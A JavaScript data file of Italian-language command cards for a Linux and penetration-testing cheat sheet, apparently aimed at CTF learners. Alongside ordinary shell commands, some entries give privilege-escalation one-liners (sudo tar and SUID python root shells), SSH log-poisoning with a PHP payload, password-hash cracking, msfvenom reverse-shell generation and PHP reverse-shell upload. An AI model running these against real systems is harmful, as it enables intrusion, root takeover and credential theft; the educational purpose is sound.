/* Front’N — schede comandi/porte e animazioni di sicurezza (dati + funzioni mount) */
const COMMANDS = [
  {g:'Dove sono e cosa c’è', c:'pwd', d:'Mostra la cartella in cui ti trovi ora (print working directory).', ex:'pwd'},
  {g:'Dove sono e cosa c’è', c:'ls', d:'Elenca i file della cartella. Con -l i dettagli, con -a anche i nascosti.', ex:'ls -la'},
  {g:'Dove sono e cosa c’è', c:'cd', d:'Entra in una cartella. cd .. torna indietro, cd da solo torna alla home.', ex:'cd /var/www'},
  {g:'Dove sono e cosa c’è', c:'tree', d:'Mostra cartelle e file ad albero.', ex:'tree -L 2'},

  {g:'File e cartelle', c:'touch', d:'Crea un file vuoto o aggiorna la data di un file.', ex:'touch note.txt'},
  {g:'File e cartelle', c:'mkdir', d:'Crea una cartella. Con -p crea anche quelle intermedie.', ex:'mkdir -p progetti/web'},
  {g:'File e cartelle', c:'cp', d:'Copia un file o, con -r, una cartella.', ex:'cp -r sito/ backup/'},
  {g:'File e cartelle', c:'mv', d:'Sposta o rinomina un file o una cartella.', ex:'mv vecchio.txt nuovo.txt'},
  {g:'File e cartelle', c:'rm', d:'Cancella un file. Con -r una cartella. Attenzione: non c’è il cestino.', ex:'rm -r vecchia-cartella/'},

  {g:'Vedere il contenuto', c:'cat', d:'Stampa tutto il contenuto di un file.', ex:'cat /etc/hosts'},
  {g:'Vedere il contenuto', c:'less', d:'Sfoglia un file lungo pagina per pagina, avanti e indietro, cerca con /. Esci con q. È il «more» migliorato.', ex:'less access.log'},
  {g:'Vedere il contenuto', c:'more', d:'Mostra un file una schermata alla volta (Spazio avanti, q esci). Più semplice di less, ma c’è ovunque, Windows compreso.', ex:'more access.log'},
  {g:'Vedere il contenuto', c:'head', d:'Mostra le prime righe (10 per default, -n per cambiarle).', ex:'head -n 20 file.txt'},
  {g:'Vedere il contenuto', c:'tail', d:'Mostra le ultime righe. Con -f segue il file in tempo reale.', ex:'tail -f /var/log/syslog'},
  {g:'Vedere il contenuto', c:'nano', d:'Editor di testo semplice nel terminale. Salvi con Ctrl+O, esci con Ctrl+X.', ex:'nano config.txt'},
  {g:'Vedere il contenuto', c:'vim', d:'Editor potente ma a modalità: all’inizio i tasti sono comandi, non testo. Quasi sempre presente sui server. Vedi il gruppo «Dentro Vim» per i tasti. Nota sicurezza: se puoi lanciarlo come root (sudo vim), da dentro «:!/bin/bash» apre una shell da root — classica privilege escalation (GTFOBins).', ex:'vim /etc/hosts'},

  {g:'Dentro Vim (tasti)', c:'i', d:'Entra in modalità inserimento: da qui scrivi il testo normalmente.', ex:'premi  i'},
  {g:'Dentro Vim (tasti)', c:'Esc', d:'Torna in modalità normale. Nel dubbio premi Esc e sei al sicuro.', ex:'premi  Esc'},
  {g:'Dentro Vim (tasti)', c:':wq', d:'Salva ed esci (write & quit). Prima premi Esc, poi scrivi :wq e Invio.', ex:'Esc  :wq'},
  {g:'Dentro Vim (tasti)', c:':q!', d:'Esci senza salvare, buttando via le modifiche.', ex:'Esc  :q!'},
  {g:'Dentro Vim (tasti)', c:':q', d:'Esci (funziona solo se non hai cambiato niente).', ex:'Esc  :q'},
  {g:'Dentro Vim (tasti)', c:'dd', d:'In modalità normale, cancella la riga intera.', ex:'Esc  dd'},
  {g:'Dentro Vim (tasti)', c:'/parola', d:'Cerca una parola nel file. n va al risultato successivo.', ex:'Esc  /password'},

  {g:'Cercare', c:'grep', d:'Cerca una parola dentro i file. Con -r in tutte le sottocartelle, -i ignora maiuscole.', ex:'grep -ri "password" .'},
  {g:'Cercare', c:'find', d:'Cerca file per nome, tipo o data in un albero di cartelle.', ex:'find / -name "*.conf"'},
  {g:'Cercare', c:'find -iname', d:'Come -name ma ignora maiuscole e minuscole. -name è case-sensitive: v2vb non trova v2Vb.', ex:'find / -iname v2Vb'},
  {g:'Cercare', c:'find -group / -user', d:'Trova i file di un certo gruppo o proprietario. -type f tiene solo i file normali.', ex:'find / -group best-group -type f 2>/dev/null'},
  {g:'Cercare', c:'find -perm', d:'Trova per permessi. -perm -o+x = eseguibili da tutti (anche dagli «altri»).', ex:'find / -type f -perm -o+x 2>/dev/null'},
  {g:'Cercare', c:'find \\( -o \\)', d:'Cerca più nomi in una volta: -o = OPPURE, le parentesi \\( \\) raggruppano le condizioni. La \\ serve perché la shell non legga le parentesi.', ex:'find / -type f \\( -name 8V2L -o -name bny0 \\) 2>/dev/null'},
  {g:'Cercare', c:'grep -lE', d:'-E attiva le regex estese (schemi di testo), -l stampa solo il nome del file. Lo schema dell’esempio trova un indirizzo IP.', ex:'grep -lE \'([0-9]{1,3}\\.){3}[0-9]{1,3}\' $FILES'},
  {g:'Cercare', c:'sha1sum', d:'Calcola l’hash SHA1 di un file. Con grep trovi quale file ha un hash preciso. Esistono anche md5sum e sha256sum.', ex:'sha1sum $FILES | grep 9d54da75'},
  {g:'Cercare', c:'wc -l', d:'Conta le righe di un file (word count). -w le parole, -c i byte.', ex:'wc -l $FILES'},
  {g:'Cercare', c:'which', d:'Dice dove si trova il programma di un comando.', ex:'which python3'},
  {g:'Cercare', c:'|', d:'La pipe: manda il risultato di un comando dentro un altro.', ex:'cat log.txt | grep error'},

  {g:'Operatori della shell', c:'&', d:'Avvia il comando in background: non aspetta che finisca e puoi continuare a lavorare. Utile per comandi lunghi o da tenere attivi.', ex:'python3 server.py &'},
  {g:'Operatori della shell', c:'&&', d:'Esegue il secondo comando solo se il primo finisce bene, uno dopo l’altro. Come una fila di domino.', ex:'cd progetto && ls'},
  {g:'Operatori della shell', c:'>', d:'Reindirizza l’output verso un file. Sovrascrive tutto quello che c’era nel file.', ex:'ls > lista.txt'},
  {g:'Operatori della shell', c:'>>', d:'Come >, ma invece di sovrascrivere aggiunge l’output in fondo al file.', ex:'echo "nuova riga" >> log.txt'},

  {g:'Operatori della shell', c:'2>/dev/null', d:'Butta via i messaggi di errore. 2 è il canale degli errori, /dev/null il «cestino». Con find / evita centinaia di «Permission denied».', ex:'find / -name flag.txt 2>/dev/null'},

  {g:'Variabili e script', c:'VAR=valore', d:'Crea una variabile: una scatola con un nome. Niente spazi attorno all’=. Maiuscole contano: $FILES e $files sono diverse. Vive solo in quel terminale.', ex:'directory="/var/log"'},
  {g:'Variabili e script', c:'$VAR', d:'Legge il contenuto della variabile: prima di eseguire, la shell sostituisce $VAR con il suo valore. Tra virgolette ("$VAR") se può contenere spazi.', ex:'echo $directory'},
  {g:'Variabili e script', c:'export IP=', d:'Salva l’indirizzo del bersaglio in una variabile, così non lo riscrivi ogni volta: da lì usi $IP (es. nmap -A $IP, smbclient -L //$IP/). export la passa anche ai programmi che lanci; per nmap o hydra cambia poco, ma non fa mai danno. Niente spazi attorno all’=, e vale solo finché tieni aperto quel terminale: se lo chiudi o rifai ssh, va rimessa.', ex:'export IP=10.10.10.5  →  nmap -A $IP'},
  {g:'Variabili e script', c:'$( )', d:'Command substitution: esegue il comando tra parentesi e ne cattura l’output, per esempio dentro una variabile. Così cerchi una volta e riusi la lista con grep, wc, ls…', ex:'FILES=$(find / -name "*.log" 2>/dev/null)'},
  {g:'Variabili e script', c:'$FILES', d:'Esempio Ninja Skills: salvi una volta la lista dei file trovati e la passi a ogni comando. La shell sostituisce $FILES con tutti i percorsi, come se li scrivessi a mano. Se chiudi il terminale o rifai ssh va ricreata.', ex:'FILES=$(find / -type f \\( -name 8V2L -o -name X1Uy \\) 2>/dev/null); ls -l $FILES'},
  {g:'Variabili e script', c:'echo', d:'Stampa testo o il contenuto di una variabile. Utile per controllare cosa c’è dentro.', ex:'echo $FILES'},
  {g:'Variabili e script', c:'for … do … done', d:'Ripete dei comandi per ogni elemento di una lista. Attenzione: " " con uno spazio non è "$directory", è un percorso diverso.', ex:'for file in "$directory"/*.log; do echo "$file"; done'},
  {g:'Variabili e script', c:'#!/bin/bash', d:'Prima riga di uno script (shebang): dice quale programma lo esegue. Poi chmod +x per renderlo eseguibile e ./ per lanciarlo.', ex:'chmod +x flag_hunt.sh && ./flag_hunt.sh'},

  {g:'Job e background', c:'Ctrl+Z', d:'Sospende (mette in pausa) il comando in primo piano e lo manda in sottofondo.', ex:'premi  Ctrl+Z'},
  {g:'Job e background', c:'jobs', d:'Elenca i job di questa finestra del terminale, ognuno con un numero tra parentesi.', ex:'jobs'},
  {g:'Job e background', c:'bg', d:'Fa ripartire in background un job sospeso: continua a lavorare mentre tu usi il terminale.', ex:'bg %1'},
  {g:'Job e background', c:'fg', d:'Riporta in primo piano un job (l’ultimo, o fg %1 per uno preciso). Es.: Ctrl+Z esci da vim, fai altro, fg per rientrare.', ex:'fg %1'},

  {g:'Automazione (cron)', c:'crontab -e', d:'Apre le tue attività programmate da modificare. Ogni riga: 5 campi di tempo + comando (min ora giorno mese giorno-sett).', ex:'crontab -e'},
  {g:'Automazione (cron)', c:'crontab -l', d:'Mostra le attività programmate già impostate. Difendendo, si controllano per trovare righe sospette (persistenza).', ex:'crontab -l'},
  {g:'Automazione (cron)', c:'* * * * *', d:'La pianificazione: minuto ora giorno-mese mese giorno-settimana. 0 3 * * * = ogni giorno alle 3; */15 * * * * = ogni 15 minuti.', ex:'0 3 * * *  /path/backup.sh'},

  {g:'Pacchetti (apt)', c:'apt update', d:'Aggiorna l’elenco dei pacchetti disponibili (non installa nulla). Si fa sempre per primo. Serve sudo.', ex:'sudo apt update'},
  {g:'Pacchetti (apt)', c:'apt upgrade', d:'Installa gli aggiornamenti dei programmi già presenti. Tenere tutto aggiornato chiude le vulnerabilità note.', ex:'sudo apt upgrade'},
  {g:'Pacchetti (apt)', c:'apt install', d:'Installa un programma dai repository, con tutte le sue dipendenze.', ex:'sudo apt install gobuster'},
  {g:'Pacchetti (apt)', c:'apt remove', d:'Disinstalla un programma. purge toglie anche la configurazione. search cerca un pacchetto (senza sudo).', ex:'sudo apt remove gobuster'},

  {g:'Permessi e utenti', c:'whoami', d:'Dice con quale utente sei collegato.', ex:'whoami'},
  {g:'Permessi e utenti', c:'chmod', d:'Cambia i permessi di un file. In numeri: r=4, w=2, x=1.', ex:'chmod 640 dati.txt'},
  {g:'Permessi e utenti', c:'chown', d:'Cambia proprietario e gruppo di un file.', ex:'chown anna:staff dati.txt'},
  {g:'Permessi e utenti', c:'ls -l / ls -ln', d:'Dettagli di un file: permessi, link, proprietario, gruppo, dimensione, data. -n mostra gli ID numerici (UID/GID) al posto dei nomi. Gli ultimi 3 caratteri dei permessi sono per «tutti gli altri».', ex:'ls -ln /etc/8V2L'},
  {g:'Permessi e utenti', c:'sudo', d:'Esegue un comando con i privilegi di amministratore (root). sudo -u anna comando lo esegue come un altro utente.', ex:'sudo apt update'},
  {g:'Permessi e utenti', c:'sudo -l', d:'Mostra quali comandi l\'utente attuale può eseguire come root. È il PRIMO controllo da fare appena entri in una macchina: se qui c\'è un programma «evadibile» (vedi GTFOBins), è spesso la via diretta a root.', ex:'sudo -l'},
  {g:'Permessi e utenti', c:'/etc/shadow', d:'Il file dove Linux salva gli HASH delle password degli utenti (non le password in chiaro). Leggibile solo da root: se riesci a leggerlo, sei quasi arrivato. Ogni riga: utente:$6$sale$hash:... Il numero dopo il primo $ dice l\'algoritmo: $1$=MD5, $5$=SHA-256, $6$=SHA-512, $y$=yescrypt. Gli hash sono salati, quindi niente CrackStation: si craccano con john/hashcat.', ex:'sudo cat /etc/shadow'},
  {g:'Permessi e utenti', c:'/etc/passwd', d:'Elenco degli account, leggibile da TUTTI. Riga: utente:x:UID:GID:info:home:shell. La «x» significa che l\'hash vero sta in /etc/shadow. UID 0 = root. Due usi offensivi: (1) enumerare gli utenti e vedere chi ha una shell valida (/bin/bash); (2) se per errore il file è SCRIVIBILE, aggiungere una riga con UID 0 e un hash che conosci = diventi root. Genera l\'hash con openssl passwd.', ex:'cat /etc/passwd ; grep -v nologin /etc/passwd'},
  {g:'Permessi e utenti', c:'getfacl', d:'Mostra le ACL (permessi fini) di un file. Oltre ai classici proprietario/gruppo/altri, le ACL danno permessi a utenti o gruppi SPECIFICI. Indizio: in ls -l un «+» alla fine (es. -rw-r--r--+) segnala che il file ha ACL. Utile in privesc: a volte un file sensibile è leggibile proprio da te via ACL, anche se i permessi classici direbbero di no.', ex:'getfacl /percorso/file'},
  {g:'Permessi e utenti', c:'setfacl', d:'Imposta o rimuove le ACL. -m modifica (u:anna:rw dà ad anna lettura/scrittura), -x rimuove una voce, -b toglie tutte le ACL. Se puoi lanciarlo come root o su file tuoi, concedi accesso a un utente preciso senza toccare gruppo e «altri».', ex:'setfacl -m u:anna:rw file.txt'},
  {g:'Permessi e utenti', c:'unshadow', d:'Unisce /etc/passwd e /etc/shadow in un unico file che John capisce (abbina nome utente e hash). È il passo prima di lanciare john sugli hash di sistema.', ex:'unshadow /etc/passwd /etc/shadow > hash.txt ; john --wordlist=rockyou.txt hash.txt'},
  {g:'Permessi e utenti', c:'/var/log/auth.log', d:"Il registro delle AUTENTICAZIONI su Linux (Debian/Ubuntu; su RedHat è /var/log/secure): accessi SSH riusciti e falliti, uso di sudo, login, cambi password. Lo legge root (o il gruppo adm). Due usi in un pentest: (1) ENUMERAZIONE — se riesci a leggerlo trovi nomi utente, IP di origine, orari, e a volte una password digitata per errore nel campo «utente», che finisce in chiaro tra i login falliti; (2) LOG POISONING → RCE — se esiste una LFI che può includere questo file, provi un login SSH con un payload PHP come nome utente, ad es. ssh '<?php system($_GET['c']); ?>'@IP: il tentativo fallito SCRIVE il tuo PHP nel log, che poi includi via LFI e viene eseguito. Difesa: permessi stretti e non fidarsi mai del contenuto dei log. Solo su bersagli autorizzati.", ex:'tail -n 50 /var/log/auth.log ; grep -iE "Failed|sudo" /var/log/auth.log'},
  {g:'Permessi e utenti', c:'/opt', d:"Cartella Linux per il software «optional»: programmi di terze parti installati a mano, fuori dal gestore dei pacchetti (app di aziende, strumenti custom, script dell'amministratore). In enumerazione è uno dei PRIMI posti da guardare: qui finisce la roba non standard, cioè spesso il punto debole — un binario SUID particolare, uno script lanciato da un cron che puoi modificare, file di configurazione con credenziali, o un'app con una CVE nota. Di solito più interessante di /usr/bin perché è «fatto in casa» e meno controllato. Guarda anche permessi e proprietario di quello che trovi.", ex:'ls -la /opt ; find /opt -type f 2>/dev/null ; find /opt -writable 2>/dev/null'},
  {g:'Permessi e utenti', c:'/etc/crontab', d:"La tabella dei cron di sistema: i lavori PROGRAMMATI che Linux esegue da solo a orari fissi. Ogni riga ha 5 campi di tempo + l'UTENTE con cui gira + il comando (es. «*/5 * * * * root /opt/backup.sh»). In privilege escalation è una miniera: cerca i job che girano come ROOT e lanciano uno SCRIPT. Se quello script — o una cartella nel suo PATH, o un carattere jolly (*) che usa — è scrivibile da te, ci metti dentro il tuo payload e al prossimo giro il cron lo esegue DA ROOT. Guarda anche /etc/cron.d/, /etc/cron.daily|hourly|weekly, il tuo crontab -l e /var/spool/cron/. Se non puoi leggerli, lo strumento pspy spia i processi e ti mostra i cron che partono, senza bisogno di permessi.", ex:'cat /etc/crontab ; ls -la /etc/cron* ; crontab -l'},
  {g:'Permessi e utenti', c:'find -perm -4000', d:'Trova i programmi con bit SUID: girano sempre coi poteri del proprietario (spesso root), anche se li lanci da utente normale. Se uno di questi è «evadibile», porta a root. Via classica di privilege escalation.', ex:'find / -perm -4000 2>/dev/null'},
  {g:'Permessi e utenti', c:'gtfobins', d:'Non è un comando ma il sito gtfobins.github.io: l’elenco dei programmi comuni (vim, tar, find, less, nmap, python...) «evadibili». Come si usa, in 3 passi. 1) Scopri cosa puoi eseguire come root: sudo -l (comandi permessi) e find / -perm -4000 2>/dev/null (programmi con bit SUID). 2) Prendi il nome del programma che esce e cercalo su gtfobins.github.io. 3) Nella scheda scegli il riquadro giusto — «Sudo» se è uscito da sudo -l, «SUID» se aveva il bit SUID — copia il comando esatto e incollalo: ti apre una shell da root. Poi cat /root/root.txt. Esempio con tar qui sotto.', ex:'sudo -l  →  cerca il programma su gtfobins.github.io'},
  {g:'Permessi e utenti', c:'tar (GTFOBins)', d:'Esempio concreto di evasione. Se sudo -l dice che puoi eseguire /bin/tar come root, la scheda «tar» di GTFOBins (riquadro Sudo) sfrutta l’azione checkpoint: ad ogni checkpoint tar esegue un comando, e lo fa con i poteri di root. Gli fai eseguire una shell e diventi root. Stessa logica per vim, find, less, ecc.: cambia solo il comando scritto nella scheda.', ex:'sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh'},
  {g:'Permessi e utenti', c:'python (SUID)', d:'Altro esempio di evasione, utilissimo quando find / -perm -4000 fa uscire un python col bit SUID. Python gira allora coi poteri del proprietario (root): gli dici di impostare l’identità a 0 (root) con setuid(0) e di aprirti una shell. Attenzione a due dettagli che fanno sbagliare: serve il setuid(0), senza quello resti utente normale; e os.system vuole UN solo argomento, quindi «/bin/bash» e basta. Controlla prima che il bit SUID ci sia davvero su QUELLA macchina: ls -la /usr/bin/python* — se nei permessi del proprietario c’è una «s» al posto della «x», è la tua via per root.', ex:'python2.7 -c \'import os; os.setuid(0); os.system("/bin/bash")\''},
  {g:'Permessi e utenti', c:'su', d:'Diventa un altro utente (su - anna), o root senza argomenti. Come runas su Windows. Esci con exit. In sicurezza è lo strumento del movimento laterale.', ex:'su - anna'},

  {g:'Sistema e processi', c:'ps', d:"Fotografa i processi in corso. ps aux li mostra tutti con utente, PID, CPU e comando (ps -ef è l'equivalente); spesso con grep per filtrare, e il PID serve a kill. In enumerazione/privesc è una tappa fissa: ps aux ti dice COSA gira e con quale UTENTE. Cerchi i processi che girano come root (servizi, script custom: possibili bersagli), le app di cui scoprire la versione e la CVE, e — chicca classica — le password passate sulla riga di comando, che in ps aux si vedono IN CHIARO (es. mysql -u root -pSegreta). È anche un modo povero per intravedere i cron che partono (ps aux ogni secondo), anche se pspy fa di meglio.", ex:'ps aux | grep -i root ; ps -ef'},
  {g:'Sistema e processi', c:'bash -x', d:"Esegue uno script mostrando OGNI comando man mano che gira (modalità trace/debug): vedi i valori reali delle variabili, i percorsi e i comandi esterni che chiama. In privilege escalation è oro quando trovi uno script che gira come root (da cron o via sudo) e vuoi capire cosa fa DAVVERO senza leggerlo riga per riga: lo tracci e salta fuori il punto debole — un binario chiamato con percorso relativo (PATH hijack), un file che fa «source» e che puoi scrivere, un carattere jolly (*). Attenzione: con bash -x lo script lo ESEGUI comunque; se vuoi solo CAPIRLO senza lanciarlo, leggilo con cat/less e guarda PATH, variabili e comandi esterni. Solo su bersagli autorizzati.", ex:'bash -x ./script.sh'},
  {g:'Sistema e processi', c:'top', d:'Mostra in tempo reale i processi e l’uso di CPU e memoria.', ex:'top'},
  {g:'Sistema e processi', c:'uptime', d:'In una riga: da quanto tempo è acceso il sistema, l’ora attuale, quanti utenti sono collegati e il «load average» (carico medio della CPU a 1, 5 e 15 minuti). In un pentest serve per due cose: un uptime piccolo dice che la macchina viene riavviata spesso (utile se stai aspettando che parta un cron o un servizio al reboot), e il load dice se c’è qualcosa di pesante in corso. Il load va letto rispetto ai core: 1.00 su 1 core = pieno, su 4 core = tranquillo. Varianti: uptime -p (pretty) mostra solo da quanto è acceso in parole (up 3 days, 2 hours); uptime -s (since) dà la data e ora esatta dell’ultimo avvio.', ex:'uptime -p   # oppure uptime -s per la data di avvio'},
  {g:'Sistema e processi', c:'kill', d:'Chiude un processo dato il suo PID. Da solo chiede gentilmente (SIGTERM). Se è bloccato, kill -9 lo termina a forza (SIGKILL), ultima spiaggia. killall chiude per nome.', ex:'kill 4821   (o  kill -9 4821)'},
  {g:'Sistema e processi', c:'df', d:'Spazio sui dischi (disk free): per ogni filesystem montato mostra dimensione, usato, disponibile, % d’uso e punto di mount. df -h in formato leggibile (GB/MB), df -T aggiunge il tipo di filesystem. In enumerazione serve soprattutto a vedere COSA è montato: dischi o condivisioni di rete extra (NFS/SMB), chiavette, partizioni insolite sotto /mnt o /media che spesso nascondono file interessanti o backup. Da non confondere con du, che invece misura quanto occupa una singola cartella.', ex:'df -h'},
  {g:'Sistema e processi', c:'free', d:'Mostra la memoria: RAM e swap, quanta usata, libera e disponibile. free -h in formato leggibile (GB/MB), free -m in megabyte. Attenzione alla colonna giusta: guarda «available» (quanta RAM resta davvero per i programmi, cache riutilizzabile compresa), non «free» che sembra sempre bassa perché Linux usa la RAM libera come cache. In pratica è il df della memoria: df per i dischi, free per la RAM.', ex:'free -h'},
  {g:'Sistema e processi', c:'uname', d:'Informazioni sul sistema. uname -a dice tutto, kernel compreso.', ex:'uname -a'},
  {g:'Sistema e processi', c:'lsb_release', d:'Dice QUALE distribuzione Linux e quale versione (Ubuntu 22.04, Debian 11, Kali...). lsb_release -a dà tutto, -d solo la descrizione in una riga. Mentre uname ti dà il kernel, questo ti dà la distro: insieme sono il modo pulito per sapere il sistema esatto e cercare exploit specifici per quella versione. Se il comando non c’è (spesso non è installato), le stesse info stanno in cat /etc/os-release (quasi sempre presente) o cat /etc/issue.', ex:'lsb_release -a   # se manca: cat /etc/os-release'},
  {g:'Sistema e processi', c:'hostname', d:'Su Linux mostra il nome della macchina. Da solo stampa il nome; hostname -I elenca gli indirizzi IP della macchina (veloce, alternativa a ip a); hostname -f dà il nome completo con il dominio (FQDN). In enumerazione il nome spesso tradisce il RUOLO del server: DC01 = domain controller, web01 = server web, backup, dev... Da non confondere con il comando hostname di Cisco (che invece IMPOSTA il nome del dispositivo).', ex:'hostname -I'},
  {g:'Sistema e processi', c:'systemctl', d:'Gestisce i servizi (systemd). status per lo stato, start/stop/restart per controllarli, enable per avviarli a ogni accensione. Di solito con sudo. systemctl status SERVIZIO mostra se è attivo (active/running) e abilitato all’avvio (enabled), il PID, l’uso di memoria e le ultime righe di log; soprattutto la riga «Loaded:» rivela il PERCORSO del file .service e la riga del processo il binario eseguito. In privilege escalation questo è oro: se quel file .service o il binario che lancia (magari come root) è scrivibile da te, puoi farci eseguire il tuo codice. Per la lista completa dei servizi: systemctl list-units --type=service.', ex:'systemctl status ssh'},
  {g:'Sistema e processi', c:'journalctl', d:'Legge i log dei servizi di systemd. Con -u solo quelli di un servizio, con -f in tempo reale.', ex:'journalctl -u ssh'},

  {g:'Rete', c:'ssh', d:'Apre una sessione sicura e cifrata sul terminale di un altro computer, per comandarlo da remoto. Esci con exit. Se SSH è stato spostato su una porta non standard, indicala con -p (la trovi con nmap).', ex:'ssh anna@192.168.1.50 -p 2222'},
  {g:'Rete', c:'scp', d:'Copia file tra due computer sulla connessione cifrata di SSH. Upload: scp file host:/percorso/. Download: scp host:/file . (il punto = qui). Con -r una cartella, con -P la porta.', ex:'scp anna@host:/etc/config.conf .'},
  {g:'Rete', c:'ssh-keygen', d:'Crea una coppia di chiavi SSH (privata + pubblica) per entrare senza password.', ex:'ssh-keygen -t ed25519'},
  {g:'Rete', c:'remmina', d:'Client grafico per il desktop remoto da Linux: vedi e usi lo SCHERMO di un’altra macchina, non solo il terminale come SSH. Parla più protocolli: RDP (Windows, porta 3389), VNC (porta 5900), SPICE e anche SSH. In un CTF/pentest lo usi quando hai GIÀ delle credenziali valide e vuoi un desktop vero sul bersaglio (tipico: Windows via RDP) invece della sola shell testuale. È la versione «con le finestre» di xfreerdp (RDP da riga di comando). Flusso: apri remmina → nuova connessione → scegli il protocollo → metti IP, utente e password. Solo su bersagli autorizzati.', ex:'remmina   # poi: nuova connessione RDP, IP, utente, password'},
  {g:'Rete', c:'telnet', d:'Collegamento remoto in chiaro (porta 23): insicuro, sostituito da SSH. Resta utile per controllare se una porta è aperta: telnet host 80. Alternativa moderna: nc.', ex:'telnet esempio.it 80'},
  {g:'Rete', c:'ftp', d:'Trasferisce file da/verso un server (porta 21), ma in chiaro: password intercettabili. Dentro: ls, get, put, bye. A volte accetta l’utente anonymous. Usa SFTP (scp) al suo posto.', ex:'ftp 10.10.10.5'},
  {g:'Rete', c:'nc', d:'netcat, il «coltellino svizzero» della rete: apre connessioni, controlla porte, trasferisce dati. nc -lvnp 4444 resta in ascolto su una porta. Erede di telnet per i test.', ex:'nc -vn 10.10.10.5 80'},
  {g:'Rete', c:'nmap', d:'Lo scanner di rete per eccellenza: trova porte aperte e, con -sV, servizio e versione. -p- tutte le porte, -A analisi completa. Prima fase di ogni test autorizzato (enumerazione).', ex:'nmap -sV -p- 10.10.10.5'},
  {g:'Rete', c:'rustscan', d:'Scanner di porte velocissimo: trova le porte aperte in pochi secondi e le passa a nmap. Tutto dopo -- va a nmap. Solo su macchine proprie o palestra.', ex:'rustscan -a 10.10.10.5 -- -sV'},
  {g:'Rete', c:'wireshark', d:'Cattura e analizza il traffico di rete con interfaccia grafica: ogni pacchetto aperto strato per strato. Filtri: http, ip.addr==X, tcp.port==21. Sul traffico in chiaro legge anche le password. Solo traffico autorizzato.', ex:'wireshark'},
  {g:'Rete', c:'tcpdump', d:'Cattura il traffico da riga di comando (la versione leggera di Wireshark). -i interfaccia, -w salva in un file .pcap da aprire poi in Wireshark. tshark è la versione testuale di Wireshark.', ex:'tcpdump -i eth0 -w cattura.pcap'},
  {g:'Rete', c:'searchsploit', d:'Cerca in Exploit-DB (copia offline, su Kali) exploit già pronti per un servizio e la versione trovati con nmap -sV. È il passo dopo la fase di enumerazione: dal nome+versione si arriva all exploit. Opzioni: -x mostra il codice, -m lo copia nella cartella attuale, -w dà il link online. Solo su bersagli autorizzati.', ex:'searchsploit vsftpd 2.3.4'},
  {g:'Rete', c:'metasploit (msfconsole)', d:'Il «coltellino svizzero» dell\'exploitation: un framework con migliaia di exploit, payload e strumenti già pronti. Si apre con msfconsole. Flusso tipico: search <servizio> → use <modulo> → show options → set RHOSTS <IP bersaglio>, set LHOST <la tua IP, tun0>, set LPORT → exploit (o run). Se va a segno ottieni una sessione, spesso una meterpreter: una shell potenziata (sysinfo, getuid, hashdump, download/upload, shell). Il fratello msfvenom genera i payload da solo (reverse shell .exe/.elf/.php). Molto comodo, ma «rumoroso» e in certi esami (OSCP) limitato; in CTF e palestra va benissimo. Solo su bersagli autorizzati.', ex:'msfconsole -q   # search ... ; use ... ; set RHOSTS IP ; set LHOST tun0 ; exploit'},
  {g:'Rete', c:'msfvenom', d:'Il generatore di payload di Metasploit (standalone, da riga di comando): crea il «proiettile» (reverse/bind shell, meterpreter) nel formato che ti serve, pronto da caricare sul bersaglio. Tre scelte: -p <payload>, i parametri LHOST (la TUA IP, tun0) e LPORT, e -f <formato> per il tipo di file. Formati tipici: exe (Windows), elf (Linux), php/jsp/war (app web), raw (da incollare). Esempi di payload: windows/x64/meterpreter/reverse_tcp, php/reverse_php, linux/x64/shell_reverse_tcp. Dopo averlo generato devi aprire il LISTENER che lo aspetta: nc -lvnp 4444 per una shell semplice, oppure in msfconsole il modulo exploit/multi/handler con lo STESSO payload, LHOST e LPORT (serve per meterpreter). Il flusso è: generi → carichi sul bersaglio → lo esegui → la shell ti torna sul listener. Solo su bersagli autorizzati.', ex:'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f exe -o shell.exe'},
  {g:'Rete', c:'burpsuite', d:'Proxy per attaccare le applicazioni web: si mette tra browser e sito e ti fa intercettare e modificare ogni richiesta HTTP. Intercept ferma la richiesta, Repeater la rispedisce modificata, Intruder prova tanti valori in automatico. Imposta il browser sul proxy 127.0.0.1:8080. Alternativa gratis: OWASP ZAP. Solo su bersagli autorizzati.', ex:'burpsuite &'},
  {g:'Rete', c:'gobuster', d:'Scopre pagine e cartelle nascoste di un sito provando una lista di nomi (brute force sulle directory). dir = cartelle, dns = sottodomini, vhost = virtual host. Con -x aggiunge estensioni a OGNI parola della lista: -x env,php,bak,old,txt. Il trucco -x env cerca i file .env (variabili d’ambiente), che spesso contengono password del database, chiavi API e token in chiaro: una miniera; .bak/.old sono backup dimenticati. Nota: -x appende l’estensione alle parole, quindi il classico /.env nella radice conviene provarlo anche a mano con curl http://IP/.env. Flag utili: -t 50 (più veloce, 50 thread), -b 403,404 (nascondi le risposte inutili). Wordlist tipica: dirb/common.txt o SecLists. Solo su bersagli autorizzati.', ex:'gobuster dir -u http://IP -w /usr/share/wordlists/dirb/common.txt -x env,php,bak -t 50'},
  {g:'Rete', c:'ffuf', d:"Fuzzer web velocissimo (scritto in Go): metti la parola chiave FUZZ dove vuoi provare una wordlist e ffuf la sostituisce a raffica. Più flessibile di gobuster perché FUZZ può andare OVUNQUE: nel percorso (trovare cartelle/file), nell'header Host (vhost e sottodomini), in un parametro (scoprire parametri nascosti) o nei dati di un form (brute del login). Sintassi base: -w wordlist -u http://IP/FUZZ. La cosa FONDAMENTALE sono i filtri, per togliere i falsi positivi: -mc codici da tenere, -fc codici da scartare, -fs scarta per dimensione della risposta, -fw per numero di parole, -ac auto-calibra da solo. Senza filtri, su un sito che risponde 200 a tutto, affoghi nel rumore. Solo su bersagli autorizzati.", ex:'ffuf -w /usr/share/wordlists/dirb/common.txt -u http://IP/FUZZ -ac'},
  {g:'Rete', c:'dirb', d:'Come gobuster ma più semplice: cerca pagine e cartelle nascoste provando una wordlist. Più lento, zero configurazione. Buono per un primo colpo veloce.', ex:'dirb http://IP /usr/share/wordlists/dirb/common.txt'},
  {g:'Rete', c:'reverse shell PHP', d:'Il trucco per entrare da una pagina di upload. Un sito in PHP esegue i file .php: se gli carichi un file che È una shell, quando lo apri il server esegue il tuo codice e ti «richiama» sul tuo computer. Su Kali ne trovi di pronte: /usr/share/webshells/php/php-reverse-shell.php, oppure cercale con find / -name "php-reverse-shell*" 2>/dev/null (in SecLists c’è quella di laudanum). Prima di caricarla aprila: cambi l’IP con quello della TUA AttackBox (vedi ip a, interfaccia tun0) e la porta; nella versione laudanum togli anche la riga che limita gli IP permessi. Poi apri il listener (nc -lvnp porta), carichi il file e lo apri dal sito: la shell torna sul netcat. Solo su bersagli autorizzati.', ex:'find / -name "php-reverse-shell*" 2>/dev/null'},
